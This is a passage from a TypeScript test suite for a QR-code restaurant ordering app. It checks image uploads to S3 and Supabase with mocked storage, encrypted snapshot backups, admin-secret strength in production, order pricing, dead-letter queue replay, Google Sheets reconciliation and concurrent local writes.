      getIdempotent: backing.getIdempotent.bind(backing),
      setIdempotent: backing.setIdempotent.bind(backing),
      checkAndSetCooldown: backing.checkAndSetCooldown.bind(backing),
      incrementRateLimit: backing.incrementRateLimit.bind(backing),
      saveTokenFamily: backing.saveTokenFamily.bind(backing),
      rotateToken: backing.rotateToken.bind(backing),
      revokeTokenFamily: backing.revokeTokenFamily.bind(backing),
      saveResetToken: backing.saveResetToken.bind(backing),
      consumeResetToken: backing.consumeResetToken.bind(backing),
      withLock: async (key, ttlMs, fn) => {
        lockLeases.push({ key, ttlMs });
        return backing.withLock(key, ttlMs, fn);
      },
      seedFeedbackOrders: backing.seedFeedbackOrders.bind(backing),
      hasFeedback: backing.hasFeedback.bind(backing),
      markFeedback: backing.markFeedback.bind(backing),
      setIntentIndex: backing.setIntentIndex.bind(backing),
      getIntentIndex: backing.getIntentIndex.bind(backing),
      setTelegramCallback: backing.setTelegramCallback.bind(backing),
      getTelegramCallback: backing.getTelegramCallback.bind(backing),
      pushDlqJob: backing.pushDlqJob.bind(backing),
      listDlqJobs: backing.listDlqJobs.bind(backing),
      listAllDlqEntries: backing.listAllDlqEntries.bind(backing),
      replaceDlqJobs: backing.replaceDlqJobs.bind(backing),
      publishEvent: backing.publishEvent.bind(backing),
      subscribeEvents: backing.subscribeEvents.bind(backing),
      ping: backing.ping.bind(backing),
    };
    g.__qrDineStore = redisSim;

    try {
      const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
      const upOk = await uploadValidatedImage({
        slug: "shree-cafe",
        buffer: png,
        declaredMime: "image/png",
        originalName: "thali.png",
      });
      expect(upOk.ok).toBe(true);
      if (upOk.ok) {
        expect(upOk.storage).toBe("s3");
        expect(upOk.url.startsWith("https://abcproj.supabase.co/storage/v1/object/public/qr-dine-assets/uploads/shree-cafe/")).toBe(true);
      }

      failNextPut = true;
      const upFail = await uploadValidatedImage({
        slug: "shree-cafe",
        buffer: png,
        declaredMime: "image/png",
        originalName: "thali.png",
      });
      expect(upFail.ok).toBe(false);
      if (!upFail.ok) {
        expect(upFail.status).toBe(503);
        expect(upFail.code).toBe("STORAGE_UPLOAD_FAILED");
      }

      // S3 snapshot must be encrypted at rest so PIN hashes / secrets never leak in public buckets
      failNextPut = false;
      const cfg = createDemoConfig();
      const snapToSave = {
        config: cfg,
        tables: [],
        menu: [],
        coupons: [],
        warnings: [],
        loadedAt: new Date().toISOString(),
      };
      await saveSnapshotReplica("sec-snap", snapToSave);
      const rawS3Snapshot = s3Objects.get("qr-dine-assets/snapshots/sec-snap.json") ?? "";
      expect(rawS3Snapshot.startsWith("enc:v1:")).toBe(true);
      expect(rawS3Snapshot.includes(cfg.qrSecret)).toBe(false);

      // Clear Redis snap key to force S3 snapshot read + decrypt
      await redisSim.del("snap:sec-snap");
      const loaded = await loadSnapshotReplica("sec-snap");
      expect(loaded?.config.qrSecret).toBe(cfg.qrSecret);
      expect(loaded?.fromFallbackSnapshot).toBe(true);

      // saveVenueTabUpdate must request a >= 45s Redis lock lease for multi-retry Sheets calls
      await redisSim.setJson("venue:snap:lease-test", snapToSave, 300);
      await saveVenueTabUpdate(
        {
          slug: "lease-test",
          restaurantName: "Lease Test",
          sheetId: "demo-saffron-courtyard",
          plan: "starter",
          status: "active",
          saPoolKey: "sa_01",
          ownerEmail: "o@example.com",
          ownerPhone: "",
          createdAt: new Date().toISOString(),
          notes: "",
        },
        { config: { ...cfg, restaurantName: "Updated Lease" } },
      );
      expect(lockLeases.find((l) => l.key === "venue:lease-test")?.ttlMs).toBeGreaterThanOrEqual(45_000);
    } finally {
      sendSpy.mockRestore();
      g.__qrDineStore = origStore;
      if (prevS3.endpoint !== undefined) process.env.S3_ENDPOINT = prevS3.endpoint;
      else delete process.env.S3_ENDPOINT;
      if (prevS3.bucket !== undefined) process.env.S3_BUCKET = prevS3.bucket;
      else delete process.env.S3_BUCKET;
      if (prevS3.key !== undefined) process.env.S3_ACCESS_KEY_ID = prevS3.key;
      else delete process.env.S3_ACCESS_KEY_ID;
      if (prevS3.secret !== undefined) process.env.S3_SECRET_ACCESS_KEY = prevS3.secret;
      else delete process.env.S3_SECRET_ACCESS_KEY;
      if (prevS3.cdn !== undefined) process.env.PUBLIC_CDN_BASE_URL = prevS3.cdn;
      else delete process.env.PUBLIC_CDN_BASE_URL;
    }
  });

  it("uploads images via native Supabase Storage REST API and encrypts private snapshot backups", async () => {
    const prevSupa = {
      url: process.env.SUPABASE_URL,
      key: process.env.SUPABASE_SECRET_KEY,
      s3Bucket: process.env.S3_BUCKET,
      s3Key: process.env.S3_ACCESS_KEY_ID,
      s3Sec: process.env.S3_SECRET_ACCESS_KEY,
      cdn: process.env.PUBLIC_CDN_BASE_URL,
    };
    delete process.env.S3_ACCESS_KEY_ID;
    delete process.env.S3_SECRET_ACCESS_KEY;
    delete process.env.PUBLIC_CDN_BASE_URL;
    process.env.SUPABASE_URL = "https://nlqrvxcsmptqpuqmbnlm.supabase.co";
    process.env.SUPABASE_SECRET_KEY = "sb_secret_test_123";

    const supaStore = new Map<string, string>();
    const origFetch = globalThis.fetch;
    globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const urlStr = String(input);
      if (init?.method === "POST" && urlStr.includes("/storage/v1/object/")) {
        const pathKey = urlStr.split("/storage/v1/object/")[1]!;
        const bodyVal = typeof init.body === "string" ? init.body : Buffer.from(init.body as Uint8Array).toString("base64");
        supaStore.set(pathKey, bodyVal);
        return new Response(JSON.stringify({ Key: pathKey }), { status: 200 });
      }
      if (urlStr.includes("/storage/v1/object/authenticated/")) {
        const pathKey = urlStr.split("/storage/v1/object/authenticated/")[1]!;
        const hit = supaStore.get(pathKey);
        if (!hit) return new Response("Not found", { status: 404 });
        return new Response(hit, { status: 200 });
      }
      return origFetch(input, init);
    }) as typeof fetch;

    const g = globalThis as unknown as { __qrDineStore?: StoreAdapter };
    const origStore = g.__qrDineStore;
    const backing = new MemoryStore();
    g.__qrDineStore = Object.assign(Object.create(Object.getPrototypeOf(backing)), backing, {
      mode: "redis" as const,
    });

    try {
      expect(isCloudStorageConfigured()).toBe(true);
      const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
      const res = await uploadValidatedImage({
        slug: "shree-cafe",
        buffer: png,
        declaredMime: "image/png",
        originalName: "paneer.png",
      });
      expect(res.ok).toBe(true);
      if (res.ok) {
        expect(res.storage).toBe("supabase");
        expect(
          res.url.startsWith(
            "https://nlqrvxcsmptqpuqmbnlm.supabase.co/storage/v1/object/public/qr-dine-assets/uploads/shree-cafe/",
          ),
        ).toBe(true);
      }

      const cfg = createDemoConfig();
      const snap = {
        config: cfg,
        tables: [],
        menu: [],
        coupons: [],
        warnings: [],
        loadedAt: new Date().toISOString(),
      };
      await saveSnapshotReplica("supa-snap", snap);
      const rawStored = supaStore.get("qr-dine-snapshots/snapshots/supa-snap.json") ?? "";
      expect(rawStored.startsWith("enc:v1:")).toBe(true);

      await backing.del("snap:supa-snap");
      const restored = await loadSnapshotReplica("supa-snap");
      expect(restored?.config.qrSecret).toBe(cfg.qrSecret);
    } finally {
      globalThis.fetch = origFetch;
      g.__qrDineStore = origStore;
      if (prevSupa.url !== undefined) process.env.SUPABASE_URL = prevSupa.url;
      else delete process.env.SUPABASE_URL;
      if (prevSupa.key !== undefined) process.env.SUPABASE_SECRET_KEY = prevSupa.key;
      else delete process.env.SUPABASE_SECRET_KEY;
      if (prevSupa.s3Bucket !== undefined) process.env.S3_BUCKET = prevSupa.s3Bucket;
      else delete process.env.S3_BUCKET;
      if (prevSupa.s3Key !== undefined) process.env.S3_ACCESS_KEY_ID = prevSupa.s3Key;
      else delete process.env.S3_ACCESS_KEY_ID;
      if (prevSupa.s3Sec !== undefined) process.env.S3_SECRET_ACCESS_KEY = prevSupa.s3Sec;
      else delete process.env.S3_SECRET_ACCESS_KEY;
      if (prevSupa.cdn !== undefined) process.env.PUBLIC_CDN_BASE_URL = prevSupa.cdn;
      else delete process.env.PUBLIC_CDN_BASE_URL;
    }
  });

  it("defines distinct loud notification sound profiles for Waiter, Kitchen, User, and Admin panels", () => {
    const panelAlerts = [
      "waiter_call",
      "waiter_ready",
      "waiter_order",
      "kitchen_ticket",
      "kitchen_bump",
      "user_order_placed",
      "user_preparing",
      "user_ready",
      "user_paid",
      "user_call",
      "user_alert",
      "admin_order",
      "admin_alert",
      "action_ok",
    ] as const;

    for (const kind of panelAlerts) {
      const notes = SOUND_PROFILES[kind];
      expect(Array.isArray(notes)).toBe(true);
      expect(notes.length).toBeGreaterThanOrEqual(1);
      for (const n of notes) {
        expect(n.freq).toBeGreaterThan(200);
        expect(n.duration).toBeGreaterThan(0.1);
        expect(n.peak).toBeGreaterThanOrEqual(0.3);
      }
    }

    // Main attention chimes across Waiter, Kitchen, and User Ready peak loudly (>= 0.6)
    expect(Math.max(...SOUND_PROFILES.waiter_call.map((n) => n.peak))).toBeGreaterThanOrEqual(0.65);
    expect(Math.max(...SOUND_PROFILES.waiter_ready.map((n) => n.peak))).toBeGreaterThanOrEqual(0.65);
    expect(Math.max(...SOUND_PROFILES.kitchen_ticket.map((n) => n.peak))).toBeGreaterThanOrEqual(0.7);
    expect(Math.max(...SOUND_PROFILES.user_ready.map((n) => n.peak))).toBeGreaterThanOrEqual(0.65);

    // Safe no-op in Node SSR environment
    expect(unlockShiftAudio()).toBe(false);
    expect(playBellChime("waiter_call")).toBe(false);
  });
});

describe("Audit Regression Fixes (Security, Sync, DLQ & Reconcile)", () => {
  it("fails closed on VENDOR_ADMIN_SECRET in production runtime", async () => {
    const { getVendorAdminSecret } = await import("@/lib/security/crypto");
    const envSnapshot = {
      NODE_ENV: process.env.NODE_ENV,
      NEXT_PHASE: process.env.NEXT_PHASE,
      VENDOR_ADMIN_SECRET: process.env.VENDOR_ADMIN_SECRET,
    };
    const mutableEnv = process.env as Record<string, string | undefined>;
    try {
      mutableEnv.NODE_ENV = "production";
      delete mutableEnv.NEXT_PHASE;

      delete mutableEnv.VENDOR_ADMIN_SECRET;
      expect(() => getVendorAdminSecret()).toThrow(/VENDOR_ADMIN_SECRET/);

      mutableEnv.VENDOR_ADMIN_SECRET = "dev-vendor-secret-change-me";
      expect(() => getVendorAdminSecret()).toThrow(/VENDOR_ADMIN_SECRET/);

      mutableEnv.VENDOR_ADMIN_SECRET = "too-short";
      expect(() => getVendorAdminSecret()).toThrow(/VENDOR_ADMIN_SECRET/);

      mutableEnv.VENDOR_ADMIN_SECRET = "prod-strong-vendor-admin-secret-2027";
      expect(getVendorAdminSecret()).toBe("prod-strong-vendor-admin-secret-2027");
    } finally {
      mutableEnv.NODE_ENV = envSnapshot.NODE_ENV;
      if (envSnapshot.NEXT_PHASE !== undefined) mutableEnv.NEXT_PHASE = envSnapshot.NEXT_PHASE;
      else delete mutableEnv.NEXT_PHASE;
      if (envSnapshot.VENDOR_ADMIN_SECRET !== undefined) {
        mutableEnv.VENDOR_ADMIN_SECRET = envSnapshot.VENDOR_ADMIN_SECRET;
      } else {
        delete mutableEnv.VENDOR_ADMIN_SECRET;
      }
    }
  });

  it("includes selectedModifierIds per variant line on 409 PRICE_CHANGED", () => {
    const config = createDemoConfig();
    const menu = createDemoMenu();
    const res = computeOrderPricing({
      itemsInput: [
        {
          itemId: "ITM-101",
          qty: 1,
          selectedModifierIds: ["medium", "half"],
          clientUnitPrice: 1,
        },
        {
          itemId: "ITM-101",
          qty: 1,
          selectedModifierIds: ["full", "medium"],
          clientUnitPrice: 2,
        },
      ],
      menu,
      coupons: [],
      config,
      enforceClientPriceMatch: true,
    });

    expect(res.ok).toBe(false);
    if (res.ok) return;
    expect(res.status).toBe(409);
    expect(res.code).toBe("PRICE_CHANGED");
    const changes = (
      res.details as {
        priceChanges: Array<{ itemId: string; selectedModifierIds?: string[] }>;
      }
    ).priceChanges;
    expect(changes).toHaveLength(2);
    expect(changes[0]?.selectedModifierIds).toEqual(["half", "medium"]);
    expect(changes[1]?.selectedModifierIds).toEqual(["full", "medium"]);
  });

  it("does not mark cluster /api/ready unhealthy when verifySheetConnection hits 403", async () => {
    await sheetPool.withBackoff(async () => "ok", { operation: "resetHealthCheck" });
    expect(sheetPool.getSheetsHealthStatus().ok).toBe(true);

    await expect(
      sheetPool.withBackoff(
        async () => {
          throw Object.assign(new Error("The caller does not have permission"), { code: 403 });
        },
        { operation: "verifySheetConnection", recordReadinessError: false },
      ),
    ).rejects.toThrow(/permission/);

    expect(sheetPool.getSheetsHealthStatus().ok).toBe(true);
  });

  it("preserves concurrent pushToDlq jobs in finalizeDlqReplay and drops failed notification jobs after 10 attempts", async () => {
    const { finalizeDlqReplay } = await import("@/lib/sheets/dlq");
    await replaceDlqJobsForSlug("dlq-concurrent", []);
    const nowIso = new Date().toISOString();
    const job1 = {
      id: "job-done-1",
      slug: "dlq-concurrent",
      sheetId: "sheet-c",
      saPoolKey: "sa_01",
      kind: "notification" as const,
      payload: {
        chatId: "-1001",
        text: "Done",
        kind: "order_ready" as const,
        targetId: "ORD-1",
      },
      attempts: 1,
      lastError: "temp",
      createdAt: nowIso,
    };
    const job2 = { ...job1, id: "job-still-fail-2" };
    await pushToDlq(job1);
    await pushToDlq(job2);

    // Concurrent push arrives while replay is running
    const job3 = { ...job1, id: "job-arrived-during-replay-3" };
    await pushToDlq(job3);

    const remaining = await finalizeDlqReplay("dlq-concurrent", new Set([job1.id, job2.id]), [
      { ...job2, attempts: 2 },
    ]);
    expect(remaining).toBe(2);
    const jobsAfter = await listDlqJobs("dlq-concurrent");
    expect(jobsAfter.map((j) => j.id).sort()).toEqual([job2.id, job3.id].sort());
    await replaceDlqJobsForSlug("dlq-concurrent", []);

    // Notification replay & 10-attempt drop
    await replaceDlqJobsForSlug("notif-dlq-venue", []);
    const notifTenant = {
      slug: "notif-dlq-venue",
      restaurantName: "Notif Venue",
      sheetId: "sheet-notif-1",
      plan: "starter" as const,
      status: "active" as const,
      saPoolKey: "sa_01",
      ownerEmail: "",
      ownerPhone: "",
      createdAt: nowIso,
      notes: "",
    };
    const resolveSpy = vi.spyOn(tenantResolver, "resolveTenant").mockResolvedValue(notifTenant);
    const origFetch = globalThis.fetch;
    const prevTgTok = process.env.TELEGRAM_BOT_TOKEN;
    process.env.TELEGRAM_BOT_TOKEN = "123456:NOTIF_DLQ_TEST";

    let failFetch = true;
    const sentUrls: string[] = [];
    globalThis.fetch = (async (input: RequestInfo | URL) => {
      sentUrls.push(String(input));
      if (failFetch) {
        return new Response(JSON.stringify({ ok: false, description: "Bad Gateway" }), {
          status: 502,
          headers: { "Content-Type": "application/json" },
        });
      }
      return new Response(JSON.stringify({ ok: true, result: { message_id: 707 } }), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      });
    }) as typeof fetch;

    try {
      await pushToDlq({
        id: "notif-poison-9",
        slug: "notif-dlq-venue",
        sheetId: "sheet-notif-1",
        saPoolKey: "sa_01",
        kind: "notification",
        payload: {
          channel: "telegram",
          chatId: "-10099",
          text: "Poison Alert",
          kind: "order_ready",
          targetId: "ORD-POISON",
        },
        attempts: 9,
        lastError: "502",
        createdAt: nowIso,
      });

      const wq = getWriteQueue();
      const firstRun = await wq.replaySlugDlq("notif-dlq-venue");
      expect(firstRun).toEqual({ replayed: 0, remaining: 0 });
      expect(await listDlqJobs("notif-dlq-venue")).toHaveLength(0);

      await pushToDlq({
        id: "notif-ok-1",
        slug: "notif-dlq-venue",
        sheetId: "sheet-notif-1",
        saPoolKey: "sa_01",
        kind: "notification",
        payload: {
          channel: "telegram",
          chatId: "-10099",
          text: "Ready Order Alert",
          kind: "order_ready",
          targetId: "ORD-OK-1",
          buttons: [
            { label: "Mark Served", slug: "notif-dlq-venue", action: "serve", targetId: "ORD-OK-1" },
          ],
        },
        attempts: 1,
        lastError: "502",
        createdAt: nowIso,
      });

      failFetch = false;
      const secondRun = await wq.replaySlugDlq("notif-dlq-venue");
      expect(secondRun).toEqual({ replayed: 1, remaining: 0 });
      expect(sentUrls.some((u) => u.includes("/sendMessage"))).toBe(true);
    } finally {
      globalThis.fetch = origFetch;
      if (prevTgTok !== undefined) process.env.TELEGRAM_BOT_TOKEN = prevTgTok;
      else delete process.env.TELEGRAM_BOT_TOKEN;
      resolveSpy.mockRestore();
      await replaceDlqJobsForSlug("notif-dlq-venue", []);
    }
  });

  it("merges pending DLQ orders during forced Sheets reconcile, preserves cold feedback history, prevents phantom cache on BackpressureError, and isolates reminder errors", async () => {
    const nowIso = new Date().toISOString();
    const { getStore } = await import("@/lib/runtime");
    const { createFeedbackRecord, listFeedbackRecords } = await import("@/lib/sheets/venue-service");
    const store = getStore();
    const reconcileTenant = {
      slug: "reconcile-venue",
      restaurantName: "Reconcile Venue",
      sheetId: "sheet-reconcile-1",
      plan: "starter" as const,
      status: "active" as const,
      saPoolKey: "sa_01",
      ownerEmail: "",
      ownerPhone: "",
      createdAt: nowIso,
      notes: "",
    };
    const bpTenant = { ...reconcileTenant, slug: "bp-venue", sheetId: "sheet-bp-1" };
    const goodRemTenant = { ...reconcileTenant, slug: "good-rem-venue", sheetId: "sheet-good-rem" };
    const badRemTenant = { ...reconcileTenant, slug: "bad-rem-venue", sheetId: "sheet-bad-rem" };

    await replaceDlqJobsForSlug("reconcile-venue", []);

    let releaseSlowAppend: () => void = () => {};
    const slowAppendGate = new Promise<void>((resolve) => {
      releaseSlowAppend = resolve;
    });

    const resolveSpy = vi
      .spyOn(tenantResolver, "resolveTenant")
      .mockImplementation(async (s) => {
        if (s === "reconcile-venue") return reconcileTenant;
        if (s === "bp-venue") return bpTenant;
        if (s === "good-rem-venue") return goodRemTenant;
        if (s === "bad-rem-venue") return badRemTenant;
        return null;
      });
    const listSpy = vi
      .spyOn(tenantResolver, "listTenants")
      .mockResolvedValue([badRemTenant, goodRemTenant]);
    const cfgSpy = vi.spyOn(sheetPool, "isGoogleSheetsConfigured").mockReturnValue(true);

    const twentyFiveMinsAgo = new Date(Date.now() - 25 * 60_000).toISOString();
    const existingFbRow = [
      "FB-OLD-1",
      nowIso,
      "ORD-OLD-1",
      "5",
      "Great food",
      "table",
    ];
    const oldServedUnpaidOrderRow = [
      "ORD-REM-1",
      twentyFiveMinsAgo,
      "2027-01-01",
      "T01",
      "Table 1",
      "Ravi",
      "9999999999",
      JSON.stringify([{ id: "ITM-1", name: "Chai", qty: 1, unitPrice: 50, modifiers: [], note: "", lineTotal: 50 }]),
      "1x Chai",
      "50",
      "0",
      "",
      "2.5",
      "0",
      "52.5",
      "",
      "served",
      "unpaid",
      "counter",
      "",
      twentyFiveMinsAgo,
      "TRUE",
      "idem-rem-1",
    ];

    const sheetsSpy = vi.spyOn(sheetPool, "getSheetsClient").mockReturnValue({
      spreadsheets: {
        values: {
          batchGet: async ({ spreadsheetId, ranges }: { spreadsheetId: string; ranges: string[] }) => {
            if (spreadsheetId === "sheet-bad-rem") {
              throw new Error("Simulated unreachable tenant sheet");
            }
            const valueRanges = ranges.map((range) => {
              if (range.startsWith("Config!")) {
                return {
                  values:
                    spreadsheetId === "sheet-good-rem"
                      ? [
                          ["key", "value"],
                          ["restaurant_name", "Good Rem Venue"],
                          ["telegram_chat_id", "-100888"],
                          ["telegram_enabled", "TRUE"],
                        ]
                      : [["key", "value"], ["restaurant_name", "Venue"]],
                };
              }
              if (range.startsWith("Tables!")) {
                return { values: [["table_id", "label", "zone", "type", "active", "qr_version"]] };
              }
              if (range.startsWith("Menu!")) {
                return { values: [["item_id", "category", "name", "description", "price", "diet_type", "image_url", "available", "prep_time_mins", "sort_order", "modifiers_json", "availability_window", "translations_json"]] };
              }
              if (range.startsWith("Coupons!")) {
                return { values: [["code", "discount_type", "discount_value", "min_order_amount", "max_discount", "expires_at", "active"]] };
              }
              if (range.startsWith("Feedback!")) {
                return { values: [["feedback_id", "created_at", "order_id", "rating", "comment", "context"], existingFbRow] };
              }
              if (range.startsWith("Orders!")) {
                return {
                  values:
                    spreadsheetId === "sheet-good-rem"
                      ? [["order_id"], oldServedUnpaidOrderRow]
                      : [["order_id"]],
                };
              }
              if (range.startsWith("Waiter_Calls!")) {
                return { values: [["call_id"]] };
              }
              return { values: [] };
            });
            return { data: { valueRanges } };
          },
          get: async ({ range }: { range: string }) => {
            if (range.startsWith("Feedback!")) {
              return {
                data: {
                  values: [["feedback_id", "created_at", "order_id", "rating", "comment", "context"], existingFbRow],
                },
              };
            }
            if (range.startsWith("Orders!")) {
              return { data: { values: [["order_id"]] } };
            }
            if (range.startsWith("Waiter_Calls!")) {
              return { data: { values: [["call_id"]] } };
            }
            return { data: { values: [] } };
          },
          append: async ({ spreadsheetId }: { spreadsheetId: string }) => {
            if (spreadsheetId === "sheet-bp-1") {
              await slowAppendGate;
              return { data: { updates: { updatedRange: "Orders!A2:W2" } } };
            }
            if (spreadsheetId === "sheet-reconcile-1") {
              throw new Error("Transient 503 append");
            }
            return { data: { updates: { updatedRange: "Feedback!A3:F3" } } };
          },
        },
      },
    } as never);

    const origFetch = globalThis.fetch;
    const prevTgTok = process.env.TELEGRAM_BOT_TOKEN;
    process.env.TELEGRAM_BOT_TOKEN = "123456:REMINDER_ISOLATION_TEST";
    const tgAlerts: string[] = [];
    globalThis.fetch = (async (_input: RequestInfo | URL, init?: RequestInit) => {
      if (init?.body) tgAlerts.push(String(init.body));
      return new Response(JSON.stringify({ ok: true, result: { message_id: 909 } }), {
        status: 200,
        headers: { "Content-Type": "application/json" },
      });
    }) as typeof fetch;

    try {
      // 1) DLQ merge across forced reconcile
      const dlqOrder = {
        orderId: "ORD-RECON-1",
        createdAt: nowIso,
        localDate: "2027-01-01",
        tableId: "T01",
        tableLabel: "Table 1",
        customerName: "Asha",
        customerPhone: "9876543210",
        items: [{ id: "ITM-1", name: "Tea", qty: 1, unitPrice: 30, modifiers: [], note: "", lineTotal: 30 }],
        itemsSummary: "1x Tea",
        subtotal: 30,
        discountAmount: 0,
        couponCode: "",
        tax: 0,
        serviceCharge: 0,
        total: 30,
        orderNote: "",
        status: "pending" as const,
        paymentStatus: "unpaid" as const,
        paymentMethod: "counter" as const,
        paymentTxnId: "",
        updatedAt: nowIso,
        kotPrinted: false,
        idempotencyKey: "idem-recon-1",
      };
      await createOrderRecord(reconcileTenant, dlqOrder);
      await new Promise((r) => setTimeout(r, 40));

      const reconciled = await getActiveOrdersAndCalls(reconcileTenant, true);
      expect(reconciled.orders.some((o) => o.orderId === "ORD-RECON-1")).toBe(true);

      // 2) Cold feedback cache must preserve existing historical rows from Sheets
      await store.del("active:feedback:reconcile-venue");
      await createFeedbackRecord(reconcileTenant, {
        feedbackId: "FB-NEW-2",
        createdAt: nowIso,
        orderId: "ORD-NEW-2",
        tableId: "T01",
        rating: 4,
        comment: "Nice ambiance",
      });
      const fbAll = await listFeedbackRecords(reconcileTenant);
      expect(fbAll.map((f) => f.feedbackId).sort()).toEqual(["FB-NEW-2", "FB-OLD-1"]);

      // 3) BackpressureError must not leave a phantom order in active:orders cache
      // Push 52 jobs: job 0 shifts immediately to in-flight, 1..50 fill the 50-slot tenant cap,
      // and createOrderRecord hits queue.length >= 50 (catching any overflow pushes cleanly).
      const wq = getWriteQueue();
      const fillPromises: Promise<void>[] = [];
      for (let i = 0; i < 51; i += 1) {
        fillPromises.push(
          wq
            .enqueueAppend({
              slug: "bp-venue",
              sheetId: "sheet-bp-1",
              saPoolKey: "sa_01",
              payload: { tabRange: "Orders!A:W", values: [[`ORD-FILL-${i}`]] },
            })
            .catch(() => {}),
        );
      }
      await new Promise((r) => setTimeout(r, 15));
      await expect(
        createOrderRecord(bpTenant, {
          ...dlqOrder,
          orderId: "ORD-PHANTOM-51",
          idempotencyKey: "idem-phantom-51",
        }),
      ).rejects.toThrow(/capacity reached/i);

      const bpActive = await store.getJson<Array<{ orderId: string }>>("active:orders:bp-venue");
      expect((bpActive ?? []).some((o) => o.orderId === "ORD-PHANTOM-51")).toBe(false);
      releaseSlowAppend?.();
      await Promise.allSettled(fillPromises);

      // 4) Telegram reminder loop isolates bad tenant and still alerts subsequent good tenant
      await checkUnpaidServedOrdersForReminders();
      await new Promise((r) => setTimeout(r, 40));
      expect(tgAlerts.some((body) => body.includes("ORD-REM-1"))).toBe(true);
    } finally {
      releaseSlowAppend?.();
      globalThis.fetch = origFetch;
      if (prevTgTok !== undefined) process.env.TELEGRAM_BOT_TOKEN = prevTgTok;
      else delete process.env.TELEGRAM_BOT_TOKEN;
      sheetsSpy.mockRestore();
      cfgSpy.mockRestore();
      listSpy.mockRestore();
      resolveSpy.mockRestore();
      await replaceDlqJobsForSlug("reconcile-venue", []);
    }
  });

  it("serializes concurrent local-storage writes without data loss, clamps negative modifier unit prices >= 0, and maps activeCategory on locale change", async () => {
    // #23: Concurrent local file writes across orders, waiter calls, and feedback must not overwrite each other
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "qrdine-local-race-"));
    const prevDataDir = process.env.DATA_DIR;
    process.env.DATA_DIR = tmpDir;
    const {
      createOrderRecord,
      createWaiterCallRecord,
      createFeedbackRecord,
    } = await import("@/lib/sheets/venue-service");
    const cfgSpy = vi.spyOn(sheetPool, "isGoogleSheetsConfigured").mockReturnValue(false);
    const localTenant = {
      slug: "local-race-cafe",
      restaurantName: "Local Race Cafe",
      sheetId: "local",
      plan: "starter" as const,
      status: "active" as const,
      saPoolKey: "sa_01",
      ownerEmail: "",
      ownerPhone: "",
      createdAt: new Date().toISOString(),
      notes: "",
    };

    try {
      const nowIso = new Date().toISOString();
      await Promise.all([
        createOrderRecord(localTenant, {
          orderId: "ORD-LOC-1",
          createdAt: nowIso,
          localDate: "2027-01-02",
          tableId: "T01",
          tableLabel: "Table 1",
          customerName: "Asha",
          customerPhone: "9876543210",
          items: [],
          itemsSummary: "1x Chai",
          subtotal: 50,
          discountAmount: 0,
          couponCode: "",
          tax: 0,
          serviceCharge: 0,
          total: 50,
          orderNote: "",
          status: "pending",
          paymentStatus: "unpaid",
          paymentMethod: "counter",
          paymentTxnId: "",
          updatedAt: nowIso,
          kotPrinted: false,
          idempotencyKey: "idem-loc-1",
        }),
        createWaiterCallRecord(localTenant, {
          callId: "CALL-LOC-1",
          createdAt: nowIso,
          tableId: "T01",
          tableLabel: "Table 1",
          requestType: "water",
          note: "",
          status: "open",
          handledBy: "",
          resolvedAt: "",
        }),
        createFeedbackRecord(localTenant, {
          feedbackId: "FB-LOC-1",
          createdAt: nowIso,
          orderId: "ORD-LOC-1",
          tableId: "T01",
          rating: 5,
          comment: "Fast!",
        }),
      ]);

      const onDisk = readLocalActiveState("local-race-cafe");
      expect(onDisk.orders.map((o) => o.orderId)).toEqual(["ORD-LOC-1"]);
      expect(onDisk.calls.map((c) => c.callId)).toEqual(["CALL-LOC-1"]);
      expect(onDisk.feedback.map((f) => f.feedbackId)).toEqual(["FB-LOC-1"]);

      // #24: Clamps negative modifier deltas so unitPrice and order total never become negative
      const negMenu = createDemoMenu();
      const targetDish = negMenu[0]!;
      targetDish.modifiers = [
        {
          id: "portion",
          name: "Portion",
          required: false,
          maxSelect: 1,
          options: [{ id: "big-discount", label: "Promo", delta: -(targetDish.price + 200) }],
        },
      ];
      expect(computeMinModifierDeltaMinor(targetDish.modifiers)).toBe(
        -Math.round((targetDish.price + 200) * 100),
      );
      const negRes = computeOrderPricing({
        itemsInput: [{ itemId: targetDish.itemId, qty: 2, selectedModifierIds: ["big-discount"] }],
        menu: negMenu,
        coupons: [],
        couponCode: "",
        config: createDemoConfig(),
        enforceClientPriceMatch: false,
      });
      expect(negRes.ok).toBe(true);
      if (negRes.ok) {
        expect(negRes.lines[0]?.unitPrice).toBe(0);
        expect(negRes.subtotal).toBe(0);
        expect(negRes.total).toBe(0);
      }

      // #25: Category selection follows translated category name on language switch and resets when absent
      expect(
        resolveActiveCategoryForReload({
          currentCategory: "Small Plates",
          prevMenu: [
            { itemId: "ITM-1", category: "Small Plates" },
            { itemId: "ITM-2", category: "Mains" },
          ],
          nextMenu: [
            { itemId: "ITM-1", category: "स्टार्टर्स" },
            { itemId: "ITM-2", category: "मुख्य व्यंजन" },
          ],
          categoriesView: "__CATEGORIES__",
          allDishesView: "__ALL__",
        }),
      ).toBe("स्टार्टर्स");

      expect(
        resolveActiveCategoryForReload({
          currentCategory: "Removed Category",
          prevMenu: [{ itemId: "ITM-OLD", category: "Removed Category" }],
          nextMenu: [{ itemId: "ITM-1", category: "Mains" }],
          categoriesView: "__CATEGORIES__",
          allDishesView: "__ALL__",
        }),
      ).toBe("__CATEGORIES__");
    } finally {
      cfgSpy.mockRestore();
      if (prevDataDir === undefined) delete process.env.DATA_DIR;
      else process.env.DATA_DIR = prevDataDir;
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
